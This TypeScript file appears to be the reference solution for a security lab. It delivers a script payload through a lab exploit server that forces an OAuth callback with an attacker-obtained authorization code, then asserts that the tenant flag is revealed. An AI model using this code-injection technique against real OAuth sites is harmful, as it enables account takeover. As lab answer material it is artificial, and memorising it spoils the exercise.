import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const codeFrom = async (c: Awaited<ReturnType<Ctx['enter']>>) => {
  const res = await c.req('/site/authorize', { headers: { 'x-lab-host': 'id.sso.example' } });
  return /code=([0-9a-f]+)/.exec(res.headers.get('x-lab-location') ?? '')![1]!;
};

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await deliver(
    c,
    "<script>location.href='https://app.northwind.example/oauth/callback?code=" +
      (await codeFrom(c)) +
      "'</script>",
  );
  const r = await c.get('/site/oauth/login?code=' + (await codeFrom(c)));
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
